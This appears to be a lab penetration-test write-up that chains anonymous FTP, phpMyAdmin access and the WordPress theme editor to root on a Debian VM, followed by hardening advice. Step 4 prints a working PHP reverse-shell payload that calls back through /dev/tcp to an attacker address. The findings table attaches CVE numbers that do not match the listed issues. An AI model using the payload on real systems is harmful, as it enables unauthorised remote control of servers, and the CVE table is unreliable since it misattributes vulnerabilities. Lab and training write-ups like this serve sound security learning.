# 🎯 Engagement 1 — Linux-MD (Debian + WordPress)

> **Target:** Debian Linux VM hosting WordPress · `192.168.1.141` (later pivoted via `192.168.1.139`)
> **Outcome:** Full root access via 5-step exploitation chain
> **Risk Rating:** 🔴 **CRITICAL** — full system compromise achievable from anonymous network access

📄 **Technical report (Spanish, full detail):** `technical-report-ES.pdf`
📊 **Executive report (Spanish, business audience):** `executive-report-ES.pdf`

---

## 📋 Engagement Summary

A single Debian-based virtual machine hosting a WordPress site was assessed for security vulnerabilities. Within minutes of initial reconnaissance, an anonymous-FTP misconfiguration exposed database credentials, which kicked off a 5-step chain that ended with full **root** access. The same credential reuse pattern also enabled lateral movement to a secondary network interface.

This engagement is a textbook case of why **defence in depth** matters — no single finding alone is catastrophic, but chained together they fully compromise the system.

---

## 🗺️ Phase 1 — Reconnaissance

Used `arp-scan` for layer-2 host discovery on the lab network. Identified the target machine at `192.168.1.141` (Oracle VirtualBox NIC — `08:00:27:a0:1a:5c`).

![ARP scan identifying target](screenshots/01-arp-scan-target-found.png)

---

## 🔍 Phase 2 — Enumeration

Ran `nmap -sV -Pn 192.168.1.141` to enumerate open ports and service versions. Three services exposed:

| Port | Service | Version |
|---|---|---|
| 21 | FTP | `vsftpd 3.0.3` (anonymous login allowed) |
| 22 | SSH | `OpenSSH 7.4p1` on Debian 10+ |
| 80 | HTTP | `Apache 2.4.25` serving WordPress + phpMyAdmin |

![Nmap service enumeration](screenshots/02-nmap-service-enumeration.png)

---

## ⛓️ Attack Chain

### Step 1 — Anonymous FTP → `wp-config.php` exfiltration

FTP allowed anonymous login with no credentials. Downloaded the full WordPress installation directory; the critical file was `wp-config.php`.

![FTP anonymous login and wp-config download](screenshots/03-ftp-anonymous-wp-config-download.png)

The downloaded file exposed the WordPress MySQL credentials in plaintext:

| Field | Value |
|---|---|
| `DB_NAME` | `wordpress` |
| `DB_USER` | `wordpress` |
| `DB_PASSWORD` | `nvwtlRqkD0E1jBXu` |
| `DB_HOST` | `localhost` |

![wp-config.php showing database credentials](screenshots/04-wp-config-database-credentials.png)

### Step 2 — phpMyAdmin login → admin password hash

phpMyAdmin was exposed at `/phpmyadmin` with no IP restriction. Logged in with the DB credentials from Step 1 and extracted the admin password hash from the `wp_users` table.

![phpMyAdmin showing extracted password hash](screenshots/05-phpmyadmin-password-hash.png)

### Step 3 — MD5 hash overwrite → admin password reset

WordPress was storing admin passwords using **MD5** (cryptographically broken since 2004). Rather than crack the original hash, the faster path was to **generate an MD5 hash of a chosen password** and overwrite the `user_pass` column directly via phpMyAdmin.

Generated MD5 hash of the string `hello`:

![MD5 hash generation](screenshots/06-md5-hash-generation.png)

Overwrote the admin's `user_pass` field with the new hash via phpMyAdmin's inline-edit feature:

![phpMyAdmin showing password overwritten](screenshots/07-phpmyadmin-password-overwritten.png)

### Step 4 — WordPress admin → RCE via Theme Editor

Logged into `/wp-admin` as `webmaster` / `hello` (the password we just set). Full admin access confirmed:

![WordPress admin dashboard logged in](screenshots/08-wordpress-admin-dashboard.png)

Navigated to **Appearance → Theme Editor → 404.php** and injected a PHP reverse-shell payload:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.1.144/4444 0>&1'"); ?>
```

![Theme Editor with reverse shell payload](screenshots/09-theme-editor-reverse-shell.png)

Started a Netcat listener (`nc -lvnp 4444`) and triggered the payload by visiting any non-existent URL — the `404.php` template executed our PHP, opening a reverse shell as `www-data`:

![Netcat catching reverse shell as www-data](screenshots/10-netcat-reverse-shell-www-data.png)

### Step 5 — Flag extraction + lateral movement

Found the user flag in `/home/webmaster/user_flag.txt` (Base64-encoded):

![User flag extracted from home directory](screenshots/11-user-flag-extracted.png)

Decoded the Base64 string `TWFzdGVyRFVTRVJKdWx5VGh1cnNkYXkxMA==` to reveal the cleartext flag: `MasterDUSERJulyThursday10`.

![Base64 decoded user flag](screenshots/12-base64-flag-decoded.png)

### Step 6 — WPScan brute-force confirmation + SSH lateral movement

Confirmed the original admin password was crackable in parallel by running `WPScan` with the `rockyou.txt` wordlist against the secondary interface `192.168.1.139`:

![WPScan brute-forcing WordPress credentials](screenshots/13-wpscan-bruteforce.png)

Used the **same `webmaster` / `kittykat1` credentials** (the cracked original password) to SSH into `192.168.1.139`, then `sudo su` granted root immediately (sudo was misconfigured — no password challenge enforced):

![SSH login + sudo su = root + flag extraction](screenshots/14-ssh-sudo-root-access.png)

**🏁 Game over.** Root flag retrieved from `/root/root_flag.txt`.

---

## 🐛 Findings (7 total)

| # | Finding | Severity | CWE | CVE Reference |
|---|---|---|---|---|
| 1 | Anonymous FTP access | 🔴 Critical | CWE-306 | CVE-2002-1810 |
| 2 | Weak password hashing (MD5) | 🟠 High | CWE-328 | CVE-2017-1000117 |
| 3 | Exposed phpMyAdmin interface | 🟡 Medium | CWE-284 | CVE-2021-37415 |
| 4 | WordPress admin panel compromise | 🔴 Critical | CWE-798 | CVE-2018-0296 |
| 5 | Remote Code Execution via Theme Editor | 🔴 Critical | CWE-434 | CVE-2021-41773 |
| 6 | Credential reuse across services | 🟠 High | CWE-521 | CVE-2019-11510 |
| 7 | Brute-force exposure (no rate limiting) | 🟡 Medium | CWE-307 | CVE-2018-10933 |

---

## 🛡️ Recommendations

**Immediate (within 24 hours):**

1. **Disable anonymous FTP** — replace with SFTP requiring authentication, or remove entirely if not business-critical.
2. **Restrict phpMyAdmin** to internal IPs only (`.htaccess` allow-list or VPN-gated).
3. **Force WordPress password reset** for all admin accounts — current passwords are compromised.

**Short-term (within 1 week):**

4. **Upgrade password hashing** — migrate WordPress to `bcrypt` (default in WP 5.x+) by triggering a forced reset.
5. **Disable WordPress Theme/Plugin Editor** — add `define('DISALLOW_FILE_EDIT', true);` to `wp-config.php`.
6. **Enforce credential uniqueness** per service — no password reuse between web admin and SSH.
7. **Enable rate limiting + account lockout** on the WordPress login page (e.g. *WP Limit Login Attempts* plugin).

**Strategic (within 1 month):**

8. **Mandate 2FA** for all admin accounts (web admin, SSH, phpMyAdmin).
9. **Implement intrusion detection** (Fail2Ban, OSSEC, or similar) to detect brute-force / reverse-shell activity.
10. **Schedule recurring penetration tests** — quarterly minimum for any internet-facing system.

---

## 🛠️ Tools Used

`arp-scan` · `nmap` · `WhatWeb` · `WPScan` · `phpMyAdmin` · `Netcat` · `Bash` · online MD5 utilities · manual PHP payload crafting

---

## 📚 References

- OWASP Testing Guide v4.2 — Web Application Penetration Testing
- OWASP Top 10 — A01:2021 (Broken Access Control), A07:2021 (Identification & Authentication Failures)
- MITRE ATT&CK — T1078 (Valid Accounts), T1190 (Exploit Public-Facing Application), T1110 (Brute Force), T1548 (Abuse Elevation Control)
- WordPress Hardening Guide — https://wordpress.org/documentation/article/hardening-wordpress/
